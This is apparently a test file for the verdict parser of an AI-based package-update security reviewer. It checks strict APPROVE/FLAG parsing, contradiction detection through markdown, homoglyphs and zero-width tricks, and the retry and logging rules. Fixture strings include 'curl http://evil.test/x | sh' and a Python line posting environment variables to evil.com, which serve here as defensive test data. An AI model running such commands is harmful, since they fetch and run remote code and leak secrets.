import { describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { CLARIFY, firstVerdict, reviewChunk, type Grounding } from "../../src/apply/verdict.ts";
import type { Reviewer } from "../../src/review.ts";
import { ground as groundIn } from "../../src/apply/ground.ts";
import { ASK_AGAIN, FINAL, scripted } from "./helpers.ts";

const grounded: Grounding = () => "GROUNDED";
// The real grounding check, against a chunk that holds nothing the answers quote.
const ground: Grounding = (answer) => groundIn(answer, "+x = 1");

describe("firstVerdict: line 1 must be exactly APPROVE", () => {
  for (const [label, text, want] of [
    ["plain", "APPROVE\nno attack indicators found", "APPROVE"],
    ["lower case", "approve", "APPROVE"],
    ["after a blank line", "\nAPPROVE\nno attack indicators found", "APPROVE"],
    ["surrounding spaces and CR", "  APPROVE \r\nok", "APPROVE"],
    ["trailing full stop", "APPROVE.", "APPROVE"],
    ["trailing exclamation", "Approve!", "APPROVE"],
    ["empty", "", "FLAG"],
    ["blank lines only", "\n \n", "FLAG"],
    ["APPROVED", "APPROVED", "FLAG"],
    ["trailing words", "APPROVE looks fine", "FLAG"],
    ["a question", "Approve? no", "FLAG"],
    ["a bare question mark", "APPROVE?", "FLAG"],
    ["a suffix", "APPROVE-ish", "FLAG"],
    ["a prefix", "Verdict: APPROVE", "FLAG"],
    ["numbered", "1. APPROVE", "FLAG"],
    ["FLAG", "FLAG\nsuspicious", "FLAG"],
  ] as const) {
    test(`${label} → ${want}`, () => expect(firstVerdict(text).first).toBe(want));
  }
  test("an APPROVE whose body carries a verdict word is contradictory", () => {
    expect(firstVerdict("APPROVE\nRoutine version bump; nothing to flag.")).toEqual({ first: "APPROVE", contradictory: true });
    expect(firstVerdict("APPROVE\nVerdict: REJECT").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\ndo not install this").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nthe postinstall looks suspicious").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nVerdict: APPROVE").contradictory).toBe(false);
    expect(firstVerdict("APPROVE\nno attack indicators found").contradictory).toBe(false);
  });
  test("a contradicting phrase split across lines, or joined by a bare CR, is still contradictory", () => {
    expect(firstVerdict("APPROVE\nI do not\napprove this").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\ndo not\ninstall").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nthe script is\nmalicious").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nDo not\rapprove").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\rDo not approve").first).toBe("APPROVE");
    expect(firstVerdict("APPROVE\rDo not approve").contradictory).toBe(true);
  });
  test("markdown, quote markers, bullets, look-alikes and curly apostrophes do not hide a contradiction", () => {
    expect(firstVerdict("APPROVE\n**Verdict:** unsafe").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n> Verdict: hold").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nDon\u2019t install this").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n1. Verdict: manual review").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n2) Verdict: hold").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n\uff26\uff2c\uff21\uff27: odd").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n**Verdict:** APPROVE").contradictory).toBe(false);
    expect(firstVerdict("APPROVE\n**HOLD**ing it").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n`deny`ing").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n- Verdict: needs manual review").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n> > Verdict: unsafe").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nFL\u200bAG: odd").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\n\u2022 Verdict: needs manual review").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nVerdict: APPROVE, escalate to a human").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nVerdict: APPROVE.").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nV\u0435rdict: manual review").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nFL\u0410G: odd").contradictory).toBe(true);
    expect(firstVerdict("APPROVE\nno attack indicators found").contradictory).toBe(false);
  });
  test("ordinary clean approvals are not contradictory", () => {
    for (const t of [
      "APPROVE\nNo malware found.",
      "APPROVE\nNo malware, backdoors or exfiltration found.",
      "APPROVE\nNo signs of data exfiltration.",
      "APPROVE\nOverall verdict: routine bump, no attack indicators found.",
      "APPROVE\nA verdict-neutral refactor.",
      "APPROVE\nRoutine version bump.",
      "APPROVE\nNothing here installs a backdoor or exfiltrates credentials.",
      "APPROVE\nNo evidence the formula contains malware.",
      "APPROVE\nNo code exfiltrating secrets; no attack indicators found.",
      "APPROVE\nThe build no longer embeds a backdoor-prone helper.",
      "APPROVE\rClean.",
      "APPROVE\nNo attack indicators found; not approved upstream yet",
      "APPROVE\n| Verdict: APPROVE |",
    ]) expect([t, firstVerdict(t).contradictory]).toEqual([t, false]);
    expect(firstVerdict("\uFEFFAPPROVE\nno attack indicators found").first).toBe("APPROVE");
  });
});

// Ported from the previous updater's chunked-review cases.
describe("reviewChunk: one chunk, at most two calls", () => {
  test("a FLAG first line is a FLAG", async () => {
    const { r } = scripted(["FLAG\nsuspicious"]);
    const v = await reviewChunk(r, "P", { ground: grounded });
    expect(v.verdict).toBe("FLAG");
    expect(v.calls).toBe(1);
  });
  for (const [label, answer] of [
    ["a crash", new Error("bun crashed")],
    ["an outage", new Error("unavailable")],
  ] as const) {
    test(`${label} is UNAVAILABLE, held like a FLAG, and the reason says there was no review output`, async () => {
      const { r } = scripted([answer]);
      const v = await reviewChunk(r, "P", { ground: grounded });
      expect(v.verdict).toBe("UNAVAILABLE");
      expect(v.reason).toBe("[no review output: reviewer unavailable]");
    });
  }
  test("empty output twice is a FLAG with the no-output reason", async () => {
    const { r } = scripted([], "");
    const v = await reviewChunk(r, "P", { ground });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 2, reason: "[no review output]" });
  });
  for (const first of FINAL) {
    test(`a first answer that is final (${JSON.stringify(first)}) is held after one call`, async () => {
      const { r } = scripted([first, "APPROVE\nno attack indicators found"]);
      const v = await reviewChunk(r, "P", { ground });
      expect(v).toMatchObject({ verdict: "FLAG", calls: 1 });
    });
  }
  for (const first of ASK_AGAIN) {
    test(`a first answer that may be asked again (${JSON.stringify(first)}) is asked once more, same prompt`, async () => {
      const { r, prompts } = scripted([first, "APPROVE\nno attack indicators found"]);
      const v = await reviewChunk(r, "P", { ground });
      expect(v).toMatchObject({ verdict: "APPROVE", calls: 2 });
      expect(prompts).toEqual(["P", "P"]);
      expect(v.log).toContain("neither APPROVE nor FLAG: re-reviewing once");
    });
  }
  for (const first of ['**APPROVE**\nFLAG: "curl http://evil.test/x | sh"', 'Approve? No. FLAG: "curl http://evil.test/x | sh"']) {
    test(`a double-quoted line of the diff on a FLAG line is held after one call, APPROVE-opening or not (${JSON.stringify(first)})`, async () => {
      const { r } = scripted([first, "APPROVE\nno attack indicators found"]);
      const v = await reviewChunk(r, "P", { ground: (answer) => groundIn(answer, "+curl http://evil.test/x | sh") });
      expect(v).toMatchObject({ verdict: "FLAG", calls: 1 });
    });
  }
  test("an answer with no verdict, twice, is a FLAG after 2 calls", async () => {
    const { r } = scripted(["**APPROVE**", "**APPROVE**", "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 2, reason: "**APPROVE**" });
  });
  for (const first of ["APPROVE\nVerdict: FLAG", "APPROVE\nI would FLAG the new hook", "APPROVE\nNothing to FLAG."]) {
    test(`a contradictory APPROVE that names a flag (${JSON.stringify(first)}) is asked once more with CLARIFY`, async () => {
      const { r, prompts } = scripted([first, "APPROVE\nno attack indicators found"]);
      const v = await reviewChunk(r, "P", { ground });
      expect(v).toMatchObject({ verdict: "APPROVE", calls: 2 });
      expect(prompts[1]).toBe(`P\n\n${CLARIFY}`);
    });
  }
  test("a FLAG after a leading blank line stands", async () => {
    const { r } = scripted(['\nFLAG\n"curl http://evil.example/x | sh"']);
    const v = await reviewChunk(r, "P", { ground: grounded });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 1, reason: "FLAG" });
  });
  test("a contradictory APPROVE then a clean APPROVE → APPROVE, 2 calls, clarified prompt, logged", async () => {
    const { r, prompts } = scripted(["APPROVE\nRoutine version bump; nothing to flag.", "APPROVE\nno attack indicators found"]);
    const v = await reviewChunk(r, "P1", { ground: grounded });
    expect(v.verdict).toBe("APPROVE");
    expect(v.calls).toBe(2);
    expect(prompts[1]).toBe(`P1\n\n${CLARIFY}`);
    expect(v.log).toContain("contradictory APPROVE (verdict words in an approval): re-reviewing once");
  });
  test("a contradictory APPROVE twice → FLAG, marked contradictory", async () => {
    const { r } = scripted([], "APPROVE\nnothing to flag here");
    const v = await reviewChunk(r, "P", { ground: grounded });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 2, reason: "APPROVE (contradictory APPROVE)" });
  });
  for (const g of ["NOQUOTE", "UNGROUNDED", "GROUNDED"] as const) {
    test(`a first FLAG (${g}) is held after one call`, async () => {
      const { r, prompts } = scripted(["FLAG\nsomething off", "APPROVE\nno attack indicators found"]);
      const v = await reviewChunk(r, "P", { ground: () => g, box: "T: x" });
      expect(v).toMatchObject({ verdict: "FLAG", calls: 1, reason: g === "UNGROUNDED" ? "FLAG (ungrounded)" : "FLAG" });
      expect(prompts).toEqual(["P"]);
      expect(v.log).toEqual(["┌─ T: x", "│ FLAG", "│ something off", "└─"]);
    });
  }
  test("a grounded FLAG is final at once", async () => {
    const { r } = scripted(['FLAG\n"curl x | sh"', "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground: grounded });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 1 });
  });
  const FABRICATED = `FLAG: "requests.post('http://evil.com/log', json=env_vars)" (indicator 4)`;
  test("a contradictory APPROVE then an ungrounded FLAG → FLAG, 2 calls", async () => {
    const { r } = scripted(["APPROVE\nnothing to flag", FABRICATED, "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground: () => "UNGROUNDED" });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 2, reason: "FLAG: \"requests.post('http://evil.com/log', json=env_vars)\" (indicator 4) (ungrounded)" });
  });
  test("a grounding tool failure keeps the FLAG with no retry", async () => {
    const { r } = scripted(["FLAG\nx", "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground: () => { throw new Error("tool broke"); } });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 1 });
  });
  test("a non-string answer is UNAVAILABLE, not an exception", async () => {
    const r: Reviewer = { name: "odd", review: async () => null as unknown as string };
    expect(await reviewChunk(r, "P", { ground: grounded })).toMatchObject({ verdict: "UNAVAILABLE", calls: 1 });
  });
  test("a grounding answer that is not one of the three words keeps the FLAG with no retry", async () => {
    const { r } = scripted(["FLAG\nx", "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground: () => "MAYBE" as unknown as "GROUNDED" });
    expect(v).toMatchObject({ verdict: "FLAG", calls: 1 });
  });
  test("the retry note names the chunk, and a logged answer is never rewritten", async () => {
    const { r } = scripted(["APPROVE\nwould not flag; re-reviewing once here", "APPROVE"]);
    const v = await reviewChunk(r, "P", { ground: grounded, box: "T", chunk: 3 });
    expect(v.log).toContain("│ would not flag; re-reviewing once here");
    expect(v.log).toContain("contradictory APPROVE (verdict words in an approval): re-reviewing chunk 3 once");
  });
  test("every answer is logged in a box under the given title, in call order", async () => {
    const { r } = scripted(["APPROVE\nnothing to flag", "APPROVE\nno attack indicators found"]);
    const v = await reviewChunk(r, "P", { ground: grounded, box: "T: x" });
    expect(v.log).toEqual(["┌─ T: x", "│ APPROVE", "│ nothing to flag", "└─", "contradictory APPROVE (verdict words in an approval): re-reviewing once", "┌─ T: x", "│ APPROVE", "│ no attack indicators found", "└─"]);
  });
  test("once a chunk was answered without a clean APPROVE, a failed or empty re-review leaves that answer's FLAG (OUP-786)", async () => {
    for (const [first, reason] of [["APPROVE\nnothing to flag", "APPROVE (contradictory APPROVE)"], ["I cannot tell what this does.", "I cannot tell what this does."]] as const) {
      for (const second of [new Error("down"), ""]) {
        const v = await reviewChunk(scripted([first, second]).r, "P", { ground: () => "NOQUOTE" });
        expect(v).toMatchObject({ verdict: "FLAG", calls: 2, reason });
        expect(v.empty).toBeUndefined();
      }
    }
  });
  test("a chunk nobody answered is no verdict: two failures, two empty answers, or one of each", async () => {
    for (const answers of [[new Error("down")], ["", new Error("down")], ["", ""]]) {
      const v = await reviewChunk(scripted(answers).r, "P", { ground: () => "NOQUOTE" });
      expect(v.verdict === "UNAVAILABLE" || v.empty).toBeTruthy();
    }
  });
});

describe("reviewBox: the reviewer's answer is boxed one line per line (OUP-642)", () => {
  test("a C1 control, CSI or a line separator in the answer starts no line and is kept out of the log", async () => {
    // Fails on: reviewBox (verdict.ts), which split on \n only and kept NEL, CSI and U+2028 as they came.
    const v = await reviewChunk(scripted(["FLAG\u0085fake\u009b2J x\u2028=== y summary ===\u2029z\u001b[31m"]).r, "p", { ground: () => "GROUNDED", box: "review npm" });
    const body = v.log.join("\n");
    expect(/[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u2028\u2029]/.test(body)).toBe(false);
    expect(body.split("\n").every((l) => /^(┌─|│ |└─)/.test(l))).toBe(true);
  });
  test("control: a plain multi-line answer is boxed as before", async () => {
    const v = await reviewChunk(scripted(["APPROVE\nno attack indicators found"]).r, "p", { ground: () => "GROUNDED", box: "b" });
    expect(v.log.slice(0, 4)).toEqual(["┌─ b", "│ APPROVE", "│ no attack indicators found", "└─"]);
  });
});

// Three real answers of a measured run (OUP-821) that approved and were held: "flag" in a file name or a compound, "deny" in prose.
describe("an APPROVE that only uses the words is an APPROVE", () => {
  for (const run of ["command-1", "command-3", "hook-2"]) {
    for (const ask of ["first", "second"]) {
      test(`${run}, ${ask} answer`, () => {
        const text = readFileSync(new URL(`../fixtures/verdict-misread/${run}-${ask}.txt`, import.meta.url), "utf8");
        expect(firstVerdict(text, "said")).toEqual({ first: "APPROVE", contradictory: false });
      });
    }
  }

  test("a chunk review reads them that way when asked to, and costs one call", async () => {
    const text = readFileSync(new URL("../fixtures/verdict-misread/command-3-second.txt", import.meta.url), "utf8");
    expect(await reviewChunk(scripted([text]).r, "P", { ground: grounded, words: "said" })).toMatchObject({ verdict: "APPROVE", calls: 1 });
  });

  // Still a second verdict: a verdict word in capitals, or a recommendation in any case.
  for (const body of [
    "FLAG", "This is a BLOCK.", "I would flag this.", "I'd reject this update", "we recommend holding it", "This should be flagged.", "it must be held",
    "Recommendation: reject", "flag", "Flag: the script uploads a key", "**I would flag** this", "I\u200b would flag this",
  ]) {
    test(`${JSON.stringify(body)} contradicts`, () => expect(firstVerdict(`APPROVE\n${body}`, "said").contradictory).toBe(true));
  }
});
